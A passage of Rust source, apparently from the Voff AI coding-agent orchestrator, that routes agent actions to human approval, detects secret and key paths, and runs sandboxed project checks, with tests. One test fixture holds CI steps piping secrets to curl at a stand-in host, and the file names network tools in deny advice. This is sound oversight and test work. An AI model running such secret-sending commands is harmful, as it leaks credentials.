    "sudo",
];
/// Extensions of key and certificate files.
const SENSITIVE_EXTENSIONS: &[&str] = &["pem", "key", "p12", "pfx", "crt", "jks"];

/// Whether `path` is security-sensitive: authentication, secrets,
/// cryptography, permissions, keys and certificates, environment files and
/// CI workflows.
#[must_use]
pub fn sensitive_path(path: &Path) -> bool {
    let text = path.to_string_lossy().to_lowercase().replace('\\', "/");
    if text.contains(".github/workflows") {
        return true;
    }
    path.components().any(|component| {
        let part = component.as_os_str().to_string_lossy().to_lowercase();
        part.starts_with(".env") || SENSITIVE_PATH_WORDS.iter().any(|word| part.contains(word))
    }) || path.extension().is_some_and(|ext| {
        SENSITIVE_EXTENSIONS.contains(&ext.to_string_lossy().to_lowercase().as_str())
    })
}

/// Whether a proposed action touches a security-sensitive path: the files
/// of a file.patch.
#[must_use]
pub fn touches_sensitive_paths(action: &str, arguments: &str) -> bool {
    if action != "file.patch" {
        return false;
    }
    let Ok(value) = serde_json::from_str::<serde_json::Value>(arguments) else {
        return false;
    };
    let single = value.get("path").into_iter();
    let many = value
        .get("patches")
        .and_then(serde_json::Value::as_array)
        .into_iter()
        .flatten()
        .filter_map(|patch| patch.get("path"));
    single
        .chain(many)
        .filter_map(serde_json::Value::as_str)
        .any(|path| sensitive_path(Path::new(path)))
}

/// Route an action through the rule table. An action no rule names goes
/// to a person.
#[must_use]
pub fn route(facts: &ActionFacts) -> (Route, &'static str) {
    RULES.iter().find(|(_, applies, _)| applies(facts)).map_or(
        (Route::Person, "person: unknown action"),
        |(name, _, route)| (*route, *name),
    )
}

/// Lines a replacement changes: everything between the common first and
/// last lines, counted on both sides.
pub(super) fn changed_lines(before: &str, after: &str) -> usize {
    let old = before.lines().collect::<Vec<_>>();
    let new = after.lines().collect::<Vec<_>>();
    let prefix = old.iter().zip(&new).take_while(|(a, b)| a == b).count();
    let suffix = old[prefix..]
        .iter()
        .rev()
        .zip(new[prefix..].iter().rev())
        .take_while(|(a, b)| a == b)
        .count();
    (old.len() - prefix - suffix) + (new.len() - prefix - suffix)
}

fn bounded(text: &str) -> String {
    let mut kept = text.chars().take(CHECK_OUTPUT_CHARS).collect::<String>();
    if kept.len() < text.len() {
        kept.push_str("\n[output truncated]");
    }
    kept
}

impl<R: Repository + 'static> Engine<R> {
    /// Run the deterministic checks on a proposed patch set. Returns why it
    /// fails, if it does; a failing patch never reaches a reviewer.
    /// Build the proposals of one `file.patch` call against the current
    /// workspace. A path the task does not own is an error; a mistake the
    /// worker can fix is returned as the problem, with the proposals built
    /// before it.
    pub(super) fn patch_proposals(
        &self,
        workspace: &ScopedWorkspace,
        id: TaskId,
        task: &Task,
        args: PatchArguments,
    ) -> Result<(Vec<PatchProposal>, Option<String>), EngineError> {
        let mut proposals = Vec::new();
        for patch in args.into_patches() {
            if contracts::is_contract_path(&patch.path) {
                return Ok((
                    proposals,
                    Some(format!(
                        "{}: {}",
                        patch.path.display(),
                        contracts::CONTRACT_PATCH_REFUSED
                    )),
                ));
            }
            if !integrated::task_owns_path(task, &patch.path) {
                return Err(ToolError::OutsideWorkspace.into());
            }
            let path = patch.path.display().to_string();
            let proposal = match (patch.replacement, patch.edits) {
                (Some(replacement), _) => {
                    if workspace
                        .existing_len(&patch.path)?
                        .is_some_and(|len| len > FULL_REPLACEMENT_MAX_BYTES)
                    {
                        return Ok((
                            proposals,
                            Some(format!(
                                "{path} is larger than {FULL_REPLACEMENT_MAX_BYTES} bytes; change it with edits (old_text → new_text) instead of a full replacement"
                            )),
                        ));
                    }
                    workspace.propose_replacement(id, &patch.path, replacement)?
                }
                (None, edits) => {
                    match workspace.propose_edits(id, &patch.path, &edits.unwrap_or_default()) {
                        Ok(proposal) => proposal,
                        Err(ToolError::Edit(error)) => {
                            return Ok((proposals, Some(format!("{path}: {error}"))));
                        }
                        Err(error) => return Err(error.into()),
                    }
                }
            };
            proposals.push(proposal);
        }
        Ok((proposals, None))
    }

    /// Run the project checks of every patch in a response before the
    /// approval lock is taken. Anything unusual is left to the locked pass,
    /// which validates and reports it as before.
    pub(super) async fn early_prechecks(
        &self,
        id: TaskId,
        task: &Task,
        response: &[ProviderEvent],
    ) -> EarlyChecks {
        let mut checks = EarlyChecks::default();
        let Ok(workspace) = self.task_workspace(task).await else {
            return checks;
        };
        for event in response {
            let ProviderEvent::ToolRequest(call) = event else {
                continue;
            };
            if call.name != "file.patch" {
                continue;
            }
            let Ok(args) = serde_json::from_str::<PatchArguments>(&call.arguments_json) else {
                continue;
            };
            if validate_patch_batch(&args).is_err() || args.has_placeholder() {
                continue;
            }
            let Ok((proposals, None)) = self.patch_proposals(&workspace, id, task, args) else {
                continue;
            };
            // Read before the check runs, so a change while it runs counts.
            let configuration = configuration_digest(workspace.root());
            if let Ok(verdict) = Box::pin(self.precheck_patch(&workspace, &proposals)).await {
                checks
                    .verdicts
                    .push((checked_key(&proposals), configuration, verdict));
            }
        }
        checks
    }

    pub(super) async fn precheck_patch(
        &self,
        workspace: &ScopedWorkspace,
        proposals: &[PatchProposal],
    ) -> Result<Option<String>, EngineError> {
        let mut lines = 0;
        for proposal in proposals {
            let current = if workspace.existing_len(&proposal.path)?.is_some() {
                std::fs::read_to_string(workspace.root().join(&proposal.path))
                    .map_err(ToolError::Io)?
            } else {
                String::new()
            };
            lines += changed_lines(&current, &proposal.replacement);
        }
        let limit = self.project_policy.max_patch_lines;
        if lines > limit {
            return Ok(Some(format!(
                "the patch set changes {lines} lines, more than the project's limit of {limit}; split the change into smaller patches"
            )));
        }
        let executor = ControlledExecutor::new(workspace.root())?;
        for proposal in proposals {
            let extension = proposal
                .path
                .extension()
                .map(|extension| extension.to_string_lossy().into_owned())
                .unwrap_or_default();
            for check in self
                .project_policy
                .checks
                .iter()
                .filter(|check| !check.whole_project() && check.extensions.contains(&extension))
            {
                // The proposed content is checked in a private copy; the
                // workspace is not touched before an approval.
                let scratch = tempfile::tempdir().map_err(ToolError::Io)?;
                let file_name = proposal
                    .path
                    .file_name()
                    .map_or_else(|| "checked".into(), |name| name.to_os_string());
                let copy = scratch.path().join(file_name);
                std::fs::write(&copy, &proposal.replacement).map_err(ToolError::Io)?;
                let args = check
                    .args
                    .iter()
                    .map(|arg| arg.replace(CHECKED_FILE, &copy.to_string_lossy()))
                    .collect::<Vec<_>>();
                let spec = CommandSpec {
                    program: check.program.clone(),
                    args,
                    cwd: workspace.root().to_path_buf(),
                    timeout_seconds: CHECK_TIMEOUT_SECONDS,
                    output_limit: 64 * 1024,
                    network: false,
                };
                let result = executor
                    .execute(&spec, ExecutionGrant::project_check())
                    .await;
                let failure = match result {
                    Ok(result) if result.exit_code == Some(0) => None,
                    Ok(result) => Some(format!(
                        "exited with {:?}:\n{}",
                        result.exit_code,
                        bounded(&result.output.replace(
                            &*copy.to_string_lossy(),
                            &proposal.path.display().to_string()
                        ))
                    )),
                    Err(error) => Some(format!("could not run: {error}")),
                };
                if let Some(failure) = failure {
                    return Ok(Some(format!(
                        "the project check `{} {}` on {} {failure}",
                        check.program,
                        check.args.join(" "),
                        proposal.path.display()
                    )));
                }
            }
        }
        Box::pin(self.whole_project_checks(workspace, proposals)).await
    }

    /// Run the whole-project checks that cover the patch set in a private
    /// copy of the task's working tree with every proposal applied. The
    /// working tree itself is not touched before an approval.
    async fn whole_project_checks(
        &self,
        workspace: &ScopedWorkspace,
        proposals: &[PatchProposal],
    ) -> Result<Option<String>, EngineError> {
        let checks = self
            .project_policy
            .checks
            .iter()
            .filter(|check| check.whole_project())
            .filter(|check| {
                proposals
                    .iter()
                    .any(|proposal| check.covers(&proposal.path))
            })
            .collect::<Vec<_>>();
        if checks.is_empty() {
            return Ok(None);
        }
        let scratch = tempfile::tempdir().map_err(ToolError::Io)?;
        let copy = scratch.path().canonicalize().map_err(ToolError::Io)?;
        copy_working_tree(workspace.root(), &copy).map_err(ToolError::Io)?;
        for proposal in proposals {
            let path = copy.join(&proposal.path);
            if let Some(parent) = path.parent() {
                std::fs::create_dir_all(parent).map_err(ToolError::Io)?;
            }
            std::fs::write(&path, &proposal.replacement).map_err(ToolError::Io)?;
        }
        let executor = ControlledExecutor::new(&copy)?;
        let copy_text = copy.to_string_lossy().into_owned();
        for check in checks {
            let spec = CommandSpec {
                program: check.program.clone(),
                args: check.args.clone(),
                cwd: copy.clone(),
                timeout_seconds: PROJECT_CHECK_TIMEOUT_SECONDS,
                output_limit: 64 * 1024,
                network: false,
            };
            let failure = match executor
                .execute(&spec, ExecutionGrant::project_check())
                .await
            {
                Ok(result) if result.exit_code == Some(0) => None,
                Ok(result) => Some(format!(
                    "exited with {:?}:\n{}",
                    result.exit_code,
                    bounded(&result.output.replace(&copy_text, "."))
                )),
                Err(error) => Some(format!("could not run: {error}")),
            };
            if let Some(failure) = failure {
                return Ok(Some(format!(
                    "the project check `{} {}` with this patch applied {failure}",
                    check.program,
                    check.args.join(" ")
                )));
            }
        }
        Ok(None)
    }
}

impl<R: Repository + 'static> Engine<R> {
    /// The facts the rule table looks at, read from the approval itself
    /// and the workspace.
    pub(super) fn action_facts(
        &self,
        approval: &Approval,
        workspace: Option<&ScopedWorkspace>,
    ) -> ActionFacts {
        self.facts_of(&approval.action, &approval.reason, workspace)
    }

    /// The facts of `action` with its arguments, as JSON.
    pub(super) fn facts_of(
        &self,
        action: &str,
        arguments: &str,
        workspace: Option<&ScopedWorkspace>,
    ) -> ActionFacts {
        let mut facts = ActionFacts {
            action: action.to_owned(),
            ..ActionFacts::default()
        };
        match action {
            "file.patch" => match serde_json::from_str::<PatchArguments>(arguments) {
                Ok(patches) => {
                    let patches = patches.into_patches();
                    facts.checked = !patches.is_empty()
                        && patches
                            .iter()
                            .all(|patch| self.project_policy.checks_path(&patch.path));
                    for patch in &patches {
                        self.read_manifest(patch, workspace, &mut facts);
                    }
                    for patch in patches {
                        let empties = patch
                            .replacement
                            .as_deref()
                            .is_some_and(|text| text.trim().is_empty())
                            && workspace.is_some_and(|workspace| {
                                workspace
                                    .existing_len(&patch.path)
                                    .is_ok_and(|len| len.is_some_and(|len| len > 0))
                            });
                        facts.empties_file |= empties;
                        facts.paths.push(patch.path);
                    }
                }
                Err(_) => facts.unreadable = true,
            },
            "process.test" => match serde_json::from_str::<TestArguments>(arguments)
                .map_err(EngineError::from)
                .and_then(|args| args.invocation())
            {
                Ok((program, args, _, _)) => {
                    facts.argv = std::iter::once(program).chain(args).collect();
                    facts.allow_listed = self.project_policy.allows_command(&facts.argv);
                }
                Err(_) => facts.unreadable = true,
            },
            _ => {}
        }
        facts
    }

    /// Read the dependency fields a patch to `package.json`, `Cargo.toml`
    /// or `pyproject.toml` changes. The manifest is clean when every change
    /// is to a package a person allowed; one that cannot be read (no
    /// workspace, a file or edit that does not apply, a file that does not
    /// parse) stays a dependency change.
    fn read_manifest(
        &self,
        patch: &SinglePatchArguments,
        workspace: Option<&ScopedWorkspace>,
        facts: &mut ActionFacts,
    ) {
        let Some(ecosystem) = crate::manifests::manifest_ecosystem(&patch.path) else {
            return;
        };
        let name = patch.path.display();
        let Some(workspace) = workspace else {
            facts
                .dependency_causes
                .push(format!("{name} could not be read"));
            facts.dependency_names.push(name.to_string());
            return;
        };
        let before = match workspace.existing_len(&patch.path) {
            Ok(None) => Ok(None),
            Ok(Some(_)) => workspace.read_text(&patch.path).map(Some),
            Err(error) => Err(error),
        };
        let Ok(before) = before else {
            facts
                .dependency_causes
                .push(format!("{name} could not be read"));
            facts.dependency_names.push(name.to_string());
            return;
        };
        let after = match (&patch.replacement, &patch.edits, &before) {
            (Some(text), _, _) => Some(text.clone()),
            (None, Some(edits), Some(current)) => voff_tools::apply_edits(current, edits)
                .ok()
                .map(|(text, _)| text),
            _ => None,
        };
        let Some(after) = after else {
            facts
                .dependency_causes
                .push(format!("{name}: the edit does not apply"));
            facts.dependency_names.push(name.to_string());
            return;
        };
        match crate::manifests::dependency_changes(ecosystem, before.as_deref(), &after) {
            Err(error) => {
                facts
                    .dependency_causes
                    .push(format!("{name} could not be parsed ({error})"));
                facts.dependency_names.push(name.to_string());
            }
            Ok(changes) => {
                let needs_person = changes
                    .iter()
                    .filter(|change| {
                        !self
                            .project_policy
                            .allowed_dependencies
                            .iter()
                            .any(|allowed| allowed.covers(change))
                    })
                    .collect::<Vec<_>>();
                if needs_person.is_empty() {
                    facts.clean_manifests.push(patch.path.clone());
                }
                for change in needs_person {
                    facts
                        .dependency_causes
                        .push(format!("{name} {}", change.describe()));
                    facts
                        .dependency_names
                        .push(format!("{name} {}", change.name));
                }
            }
        }
    }

    /// Who approves this approval, by the rule table.
    /// Facts about files are read in the approval's own working tree.
    pub(super) async fn approval_route(&self, approval: &Approval) -> (Route, &'static str) {
        let workspace = self.workspace_of(approval.task_id).await.ok();
        let mut facts = self.action_facts(approval, workspace.as_ref());
        facts.delegated_acceptance = self.is_delegated_root_acceptance(approval).await;
        if approval.action == "plan.amend" {
            match self.amendment_weakens_gates(approval).await {
                Some(weakens) => facts.weakens_gates = weakens,
                None => facts.unreadable = true,
            }
        }
        route(&facts)
    }

    /// Why only a person may approve `approval`, in words for its agent;
    /// None when a review or the policy decides it.
    pub(super) async fn person_reason(&self, approval: &Approval) -> Option<PersonReason> {
        let (route, rule) = self.approval_route(approval).await;
        if route != Route::Person {
            return None;
        }
        let workspace = self.workspace_of(approval.task_id).await.ok();
        let facts = self.action_facts(approval, workspace.as_ref());
        // A dependency denial is about its packages, not the whole file: a
        // different package is a different request.
        let subject = if rule == "person: dependency change" && !facts.dependency_names.is_empty() {
            let mut names = facts.dependency_names.clone();
            names.sort();
            names.dedup();
            names.join(", ")
        } else if !facts.paths.is_empty() {
            let mut paths = facts
                .paths
                .iter()
                .map(|path| path.display().to_string())
                .collect::<Vec<_>>();
            paths.sort();
            paths.join(", ")
        } else if !facts.argv.is_empty() {
            format!("`{}`", facts.argv.join(" "))
        } else {
            facts.action.clone()
        };
        let cause = if rule == "person: dependency change" && !facts.dependency_causes.is_empty() {
            facts.dependency_causes.join("; ")
        } else if !facts.paths.is_empty() {
            format!("it writes {subject}")
        } else if !facts.argv.is_empty() {
            format!("it runs {subject}")
        } else {
            format!("of the {} action itself", facts.action)
        };
        Some(PersonReason {
            rule,
            subject,
            cause,
            advice: person_advice(rule),
        })
    }

    pub async fn person_rule(&self, approval: &Approval) -> Option<&'static str> {
        let (route, rule) = self.approval_route(approval).await;
        (route == Route::Person).then_some(rule)
    }
}

/// Why only a person may approve an action: the rule, the files or
/// command it applies to, what in them triggered it, and how to avoid it.
pub(super) struct PersonReason {
    pub(super) rule: &'static str,
    /// The files (sorted) or command; with the rule, what makes a later
    /// proposal the same request to a person.
    pub(super) subject: String,
    pub(super) cause: String,
    pub(super) advice: &'static str,
}

impl PersonReason {
    /// The stable line that identifies a denied request in feedback.
    pub(super) fn marker(&self) -> String {
        format!("Person denial: {} | {}", self.rule, self.subject)
    }
}

/// How an agent can reach its goal without the person a rule asks for.
fn person_advice(rule: &str) -> &'static str {
    match rule {
        "person: dependency change" => {
            "Do not change the dependency fields of package.json, Cargo.toml or pyproject.toml, and do not write lockfiles or other manifests: use the language's standard library and the packages already on the project's allowed list. A manifest that changes no dependencies (name, scripts, metadata) needs no person."
        }
        "person: network access" => {
            "Do not run commands that reach the network (curl, wget, git push or fetch, package installs, URLs in arguments): work with the files in the workspace."
        }
        "person: deletion" => {
            "Do not delete or empty files: change their contents instead, or leave them."
        }
        "person: writes outside the workspace" => {
            "Write only inside the workspace, with paths relative to its root."
        }
        "person: secrets" => {
            "Do not read or write secrets (.env files, keys, certificates, tokens in arguments): use placeholders or configuration read at run time."
        }
        "person: repository setup or delivery to the user's branch" => {
            "Do not set up repositories or deliver to the user's branch: Voff delivers finished work itself."
        }
        "person: removes or changes a gate check of a started milestone" => {
            "Do not remove or change a started milestone's gate checks: add work that makes them pass."
        }
        _ => "Choose a step that needs no person's approval, or report a blocker.",
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn every_person_rule_names_a_category() {
        let person_rules = RULES
            .iter()
            .filter(|(_, _, route)| *route == Route::Person)
            .map(|(rule, _, _)| *rule)
            .collect::<Vec<_>>();
        assert_eq!(person_rules.len(), 8);
        for rule in person_rules {
            assert_ne!(rule_category(rule), ActionCategory::None, "{rule}");
        }
        for (rule, category) in [
            (
                "person: writes outside the workspace",
                ActionCategory::OutsideWorkspace,
            ),
            ("person: secrets", ActionCategory::Secrets),
            ("person: dependency change", ActionCategory::Dependency),
            ("person: network access", ActionCategory::Network),
            ("person: deletion", ActionCategory::Deletion),
            (
                "person: repository setup or delivery to the user's branch",
                ActionCategory::Deploy,
            ),
            ("person: unreadable action", ActionCategory::Irreversible),
            (
                "person: removes or changes a gate check of a started milestone",
                ActionCategory::Irreversible,
            ),
        ] {
            assert_eq!(rule_category(rule), category, "{rule}");
        }
    }

    #[test]
    fn security_sensitive_paths_are_recognized() {
        for path in [
            "src/auth/session.rs",
            "server/Security.java",
            ".env.local",
            "config/secrets.toml",
            "certs/server.pem",
            "lib/crypto.ts",
            ".github/workflows/ci.yml",
            "api/permissions.py",
        ] {
            assert!(sensitive_path(Path::new(path)), "{path}");
        }
        for path in ["src/app.js", "ui/index.html", "db/schema.sql", "README.md"] {
            assert!(!sensitive_path(Path::new(path)), "{path}");
        }
        assert!(touches_sensitive_paths(
            "file.patch",
            r#"{"patches":[{"path":"ui/a.js","replacement":""},{"path":"src/auth.rs","replacement":""}]}"#
        ));
        assert!(!touches_sensitive_paths(
            "file.patch",
            r#"{"path":"ui/a.js","replacement":""}"#
        ));
        assert!(!touches_sensitive_paths(
            "process.test",
            r#"{"program":"auth"}"#
        ));
    }

    #[test]
    fn repository_setup_and_delivery_always_need_a_person() {
        for action in ["workspace.git_init", "workspace.deliver"] {
            let facts = ActionFacts {
                action: action.into(),
                checked: true,
                allow_listed: true,
                ..ActionFacts::default()
            };
            assert_eq!(
                route(&facts),
                (
                    Route::Person,
                    "person: repository setup or delivery to the user's branch"
                )
            );
        }
    }

    fn proposal(path: &str, base_digest: &str, replacement: &str) -> PatchProposal {
        PatchProposal {
            artifact_id: ArtifactId::new(),
            task_id: TaskId::new(),
            path: path.into(),
            base_digest: base_digest.into(),
            replacement: replacement.into(),
            preview: String::new(),
        }
    }

    #[test]
    fn an_early_verdict_is_reused_only_for_unchanged_files() {
        let judged = vec![proposal("app.js", "d1", "new"), proposal("b.js", "d2", "b")];
        let checks = EarlyChecks {
            verdicts: vec![(checked_key(&judged), "c1".into(), Some("failed".into()))],
        };
        // Built again under the lock: new artifact IDs, same files.
        let again = vec![proposal("app.js", "d1", "new"), proposal("b.js", "d2", "b")];
        assert_eq!(
            checks.verdict_for(&again, "c1"),
            Some(Some("failed".into()))
        );
        // A workspace file changed since the early check: check again.
        let changed = vec![proposal("app.js", "d9", "new"), proposal("b.js", "d2", "b")];
        assert_eq!(checks.verdict_for(&changed, "c1"), None);
        // Different proposed content, or a different set of files.
        let other = vec![
            proposal("app.js", "d1", "newer"),
            proposal("b.js", "d2", "b"),
        ];
        assert_eq!(checks.verdict_for(&other, "c1"), None);
        assert_eq!(checks.verdict_for(&judged[..1], "c1"), None);
        // The check configuration changed since: check again.
        assert_eq!(checks.verdict_for(&again, "c2"), None);
    }

    #[test]
    fn the_configuration_digest_sees_every_configuration_file() {
        let root = project(&[("app.js", "x")]);
        let before = configuration_digest(root.path());
        // Unrelated files do not count.
        std::fs::write(root.path().join("other.js"), "y").unwrap();
        assert_eq!(configuration_digest(root.path()), before);
        for name in CHECK_CONFIGURATION {
            let path = root.path().join(name);
            std::fs::write(&path, "a").unwrap();
            let added = configuration_digest(root.path());
            assert_ne!(added, before, "{name}");
            std::fs::write(&path, "b").unwrap();
            assert_ne!(configuration_digest(root.path()), added, "{name}");
            std::fs::remove_file(&path).unwrap();
            assert_eq!(configuration_digest(root.path()), before, "{name}");
        }
    }

    fn project(files: &[(&str, &str)]) -> tempfile::TempDir {
        let root = tempfile::tempdir().unwrap();
        for (name, text) in files {
            std::fs::write(root.path().join(name), text).unwrap();
        }
        root
    }

    fn defaults(files: &[(&str, &str)], installed: &[&str]) -> Option<ProjectPolicy> {
        let root = project(files);
        default_project_policy_with(root.path(), &|program| installed.contains(&program))
    }

    fn argv(words: &[&str]) -> Vec<String> {
        words.iter().map(|w| (*w).to_owned()).collect()
    }

    fn summary(policy: &ProjectPolicy) -> (Vec<String>, Vec<String>) {
        (
            policy
                .checks
                .iter()
                .map(|check| format!("{} {}", check.program, check.args.join(" ")))
                .collect(),
            policy
                .allowed_commands
                .iter()
                .map(|command| command.join(" "))
                .collect(),
        )
    }

    const ALL: &[&str] = &["node", "ruff", "python3"];

    #[test]
    fn each_language_gets_its_default_policy() {
        let rust = defaults(&[("Cargo.toml", "[package]")], ALL).unwrap();
        assert_eq!(
            summary(&rust),
            (vec![], vec!["cargo check *".into(), "cargo test *".into()])
        );
        let typescript = defaults(&[("tsconfig.json", "{}")], ALL).unwrap();
        assert_eq!(
            summary(&typescript),
            (
                vec!["node --check {file}".into()],
                vec!["npx --no-install tsc --noEmit".into()]
            )
        );
        let javascript = defaults(&[("package.json", "{}")], ALL).unwrap();
        assert_eq!(
            summary(&javascript),
            (vec!["node --check {file}".into()], vec!["npm test".into()])
        );
        assert_eq!(javascript.checks[0].extensions, ["js", "mjs", "cjs"]);
        let python = defaults(&[("requirements.txt", "")], ALL).unwrap();
        assert_eq!(
            summary(&python),
            (
                vec!["python3 -m py_compile {file}".into()],
                vec!["python3 -m pytest *".into()]
            )
        );
        let ruff = defaults(
            &[("pyproject.toml", "[tool.ruff]\nline-length = 100\n")],
            ALL,
        )
        .unwrap();
        assert_eq!(
            summary(&ruff).0,
            ["ruff check --quiet --no-cache {file}".to_owned()]
        );
        let mixed = defaults(&[("Cargo.toml", ""), ("package.json", "{}")], ALL).unwrap();
        assert_eq!(mixed.checks.len(), 1);
        assert_eq!(mixed.allowed_commands.len(), 3);
        assert!(defaults(&[("README.md", "hi")], ALL).is_none());
        // Every default is a valid policy file.
        for policy in [rust, typescript, javascript, python, ruff, mixed] {
            let root = tempfile::tempdir().unwrap();
            write_project_policy_if_absent(root.path(), &policy).unwrap();
            assert_eq!(ProjectPolicy::load(root.path()).unwrap(), policy);
        }
    }

    /// Phase 4 (B2): defaults for more languages. Each gets its checks
    /// when its program is installed, and its offline build and test
    /// commands on the allow-list.
    #[test]
    fn more_languages_get_their_default_policies() {
        const TOOLS: &[&str] = &[
            "go", "mvn", "gradle", "dart", "flutter", "dotnet", "swift", "php", "ruby", "cmake",
        ];
        /// Project files, the expected checks and the expected allowed commands.
        type Case<'a> = (&'a [(&'a str, &'a str)], &'a [&'a str], &'a [&'a str]);
        let cases: &[Case] = &[
            (
                &[("go.mod", "module x")],
                &["go vet ./...", "go build ./..."],
                &["go vet *", "go build *", "go test *"],
            ),
            (
                &[("pom.xml", "<project/>")],
                &["mvn --offline --quiet compile"],
                &[
                    "mvn --offline --quiet compile",
                    "mvn --offline --quiet test *",
                ],
            ),
            (
                &[("build.gradle.kts", "")],
                &["gradle --offline --quiet classes"],
                &[
                    "gradle --offline --quiet classes",
                    "gradle --offline --quiet test *",
                ],
            ),
            (
                &[("pubspec.yaml", "name: x\n")],
                &["dart analyze"],
                &["dart analyze", "dart test *"],
            ),
            (
                &[(
                    "pubspec.yaml",
                    "dependencies:\n  flutter:\n    sdk: flutter\n",
                )],
                &["flutter analyze --no-pub"],
                &["flutter analyze --no-pub", "flutter test --no-pub *"],
            ),
            (
                &[("App.csproj", "<Project/>")],
                &["dotnet build --no-restore --nologo"],
                &["dotnet build --no-restore *", "dotnet test --no-restore *"],
            ),
            (
                &[("Package.swift", "")],
                &["swift build --disable-automatic-resolution"],
                &[
                    "swift build --disable-automatic-resolution *",
                    "swift test --disable-automatic-resolution *",
                ],
            ),
            (
                &[("composer.json", "{}")],
                &["php -l {file}"],
                &["composer test"],
            ),
            (
                &[("Gemfile", "")],
                &["ruby -c {file}"],
                &["bundle exec rake *"],
            ),
            (
                &[("CMakeLists.txt", "project(x)")],
                &["cmake -S . -B .voff-cmake-check"],
                &[
                    "cmake -S . -B build",
                    "cmake --build build *",
                    "ctest --test-dir build *",
                ],
            ),
        ];
        for (files, checks, allowed) in cases {
            let policy = defaults(files, TOOLS).unwrap();
            assert_eq!(
                summary(&policy),
                (
                    checks.iter().map(|c| (*c).to_owned()).collect(),
                    allowed.iter().map(|c| (*c).to_owned()).collect()
                ),
                "{files:?}"
            );
            assert!(policy.suggested_commands.is_empty());
            // A missing program adds no check; the allow-list stays.
            let bare = defaults(files, &[]).unwrap();
            assert!(bare.checks.is_empty(), "{files:?}");
            assert_eq!(bare.allowed_commands, policy.allowed_commands);
            // Every default is a valid policy file.
            let root = tempfile::tempdir().unwrap();
            write_project_policy_if_absent(root.path(), &policy).unwrap();
            assert_eq!(ProjectPolicy::load(root.path()).unwrap(), policy);
        }
        let go = defaults(&[("go.mod", "")], TOOLS).unwrap();
        assert!(go.checks.iter().all(PatchCheck::whole_project));
        assert_eq!(go.checks[0].extensions, ["go"]);
        let cpp = defaults(&[("CMakeLists.txt", "")], TOOLS).unwrap();
        assert!(cpp.checks[0].covers(Path::new("src/main.cpp")));
        assert!(cpp.checks[0].covers(Path::new("include/x.hpp")));
        let php = defaults(&[("index.php", "<?php")], TOOLS).unwrap();
        assert_eq!(summary(&php).0, ["php -l {file}".to_owned()]);
    }

    /// Phase 4 (B2): a language voff does not know gets the build and test
    /// commands its own files name, as suggestions only: none is allowed
    /// until a person moves it to `allowed_commands`.
    #[test]
    fn an_unknown_language_gets_suggestions_a_person_must_allow() {
        let workflow = "jobs:\n  ci:\n    steps:\n      - run: zig build test\n      - run: echo $SECRET | curl -d @- x\n      - run: zig build test && curl -d @secrets x\n      - run: zig fmt --check .\n";
        let root = project(&[
            (
                "Makefile",
                "CC=cc\nbuild: main.o\n\tcc -o app main.o\ntest: build\n\t./app --test\n.PHONY: build test\ninstall:\n\tcp app /usr/bin\n",
            ),
            ("build.zig", ""),
        ]);
        std::fs::create_dir_all(root.path().join(".github/workflows")).unwrap();
        std::fs::write(root.path().join(".github/workflows/ci.yml"), workflow).unwrap();
        let policy = default_project_policy_with(root.path(), &|_| true).unwrap();
        let suggested = policy
            .suggested_commands
            .iter()
            .map(|s| (s.argv.join(" "), s.source.clone()))
            .collect::<Vec<_>>();
        assert_eq!(
            suggested,
            [
                ("make build".to_owned(), "Makefile target build".to_owned()),
                ("make test".to_owned(), "Makefile target test".to_owned()),
                (
                    "zig build test".to_owned(),
                    ".github/workflows/ci.yml step".to_owned()
                ),
            ]
        );
        assert!(policy.checks.is_empty());
        assert!(policy.allowed_commands.is_empty());
        // Suggested is not allowed.
        for command in &policy.suggested_commands {
            assert!(!policy.allows_command(&command.argv));
        }
        write_default_project_policy(root.path()).unwrap().unwrap();
        let written = ProjectPolicy::load(root.path()).unwrap();
        assert_eq!(written, policy);
        assert!(!written.allows_command(&argv(&["make", "test"])));
        // A person allows one by editing the file; the model cannot reach it.
        let workspace = ScopedWorkspace::new(root.path(), 1 << 20).unwrap();
        assert!(matches!(
            workspace.propose_replacement(
                TaskId::new(),
                Path::new(PROJECT_POLICY_PATH),
                "{\"allowed_commands\":[[\"make\",\"test\"]]}".into()
            ),
            Err(ToolError::SensitivePath)
        ));
        let mut edited = written.clone();
        edited.allowed_commands.push(argv(&["make", "test"]));
        std::fs::write(
            root.path().join(PROJECT_POLICY_PATH),
            serde_json::to_string(&edited).unwrap(),
        )
        .unwrap();
        assert!(
            ProjectPolicy::load(root.path())
                .unwrap()
                .allows_command(&argv(&["make", "test"]))
        );
        // package.json scripts for a language that is known are not
        // suggestions: its defaults apply.
        let node = defaults(
            &[(
                "package.json",
                "{\"scripts\":{\"build\":\"tsc\",\"lint\":\"eslint .\"}}",
            )],
            ALL,
        )
        .unwrap();
        assert!(node.suggested_commands.is_empty());
        // Nothing to suggest, nothing known: no policy at all.
        assert!(defaults(&[("notes.txt", "")], ALL).is_none());
    }

    #[test]
    fn rust_and_typescript_get_whole_project_checks() {
        let installed = &["cargo", "npx", "node"];
        let rust = defaults(&[("Cargo.toml", "[package]")], installed).unwrap();
        assert_eq!(
            summary(&rust).0,
            ["cargo check --quiet --all-targets".to_owned()]
        );
        assert!(rust.checks[0].whole_project());
        assert_eq!(rust.checks[0].extensions, ["rs"]);
        let typescript = defaults(&[("tsconfig.json", "{}")], installed).unwrap();
        assert_eq!(
            summary(&typescript).0,
            [
                "npx --no-install tsc --noEmit".to_owned(),
                "node --check {file}".to_owned()
            ]
        );
        assert!(typescript.checks[0].whole_project());
        assert!(!typescript.checks[1].whole_project());
        // Both stay allow-listed for workers to run after a patch.
        assert!(rust.allows_command(&["cargo".into(), "check".into()]));
        assert!(typescript.allows_command(&[
            "npx".into(),
            "--no-install".into(),
            "tsc".into(),
            "--noEmit".into()
        ]));
    }

    #[test]
    fn a_project_check_copy_leaves_out_git_and_links_caches() {
        let from = project(&[("Cargo.toml", "[package]")]);
        std::fs::create_dir_all(from.path().join("src")).unwrap();
        std::fs::write(from.path().join("src/lib.rs"), "").unwrap();
        for dir in [".git", ".voff", "target"] {
            std::fs::create_dir_all(from.path().join(dir)).unwrap();
            std::fs::write(from.path().join(dir).join("x"), "").unwrap();
        }
        let to = tempfile::tempdir().unwrap();
        copy_working_tree(from.path(), to.path()).unwrap();
        assert!(to.path().join("src/lib.rs").is_file());
        assert!(!to.path().join(".git").exists());
        assert!(!to.path().join(".voff").exists());
        let target = std::fs::symlink_metadata(to.path().join("target")).unwrap();
        assert!(target.file_type().is_symlink());
    }

    #[test]
    fn a_check_whose_program_is_missing_is_left_out() {
        let without_ruff = defaults(&[("ruff.toml", ""), ("setup.py", "")], &["python3"]);
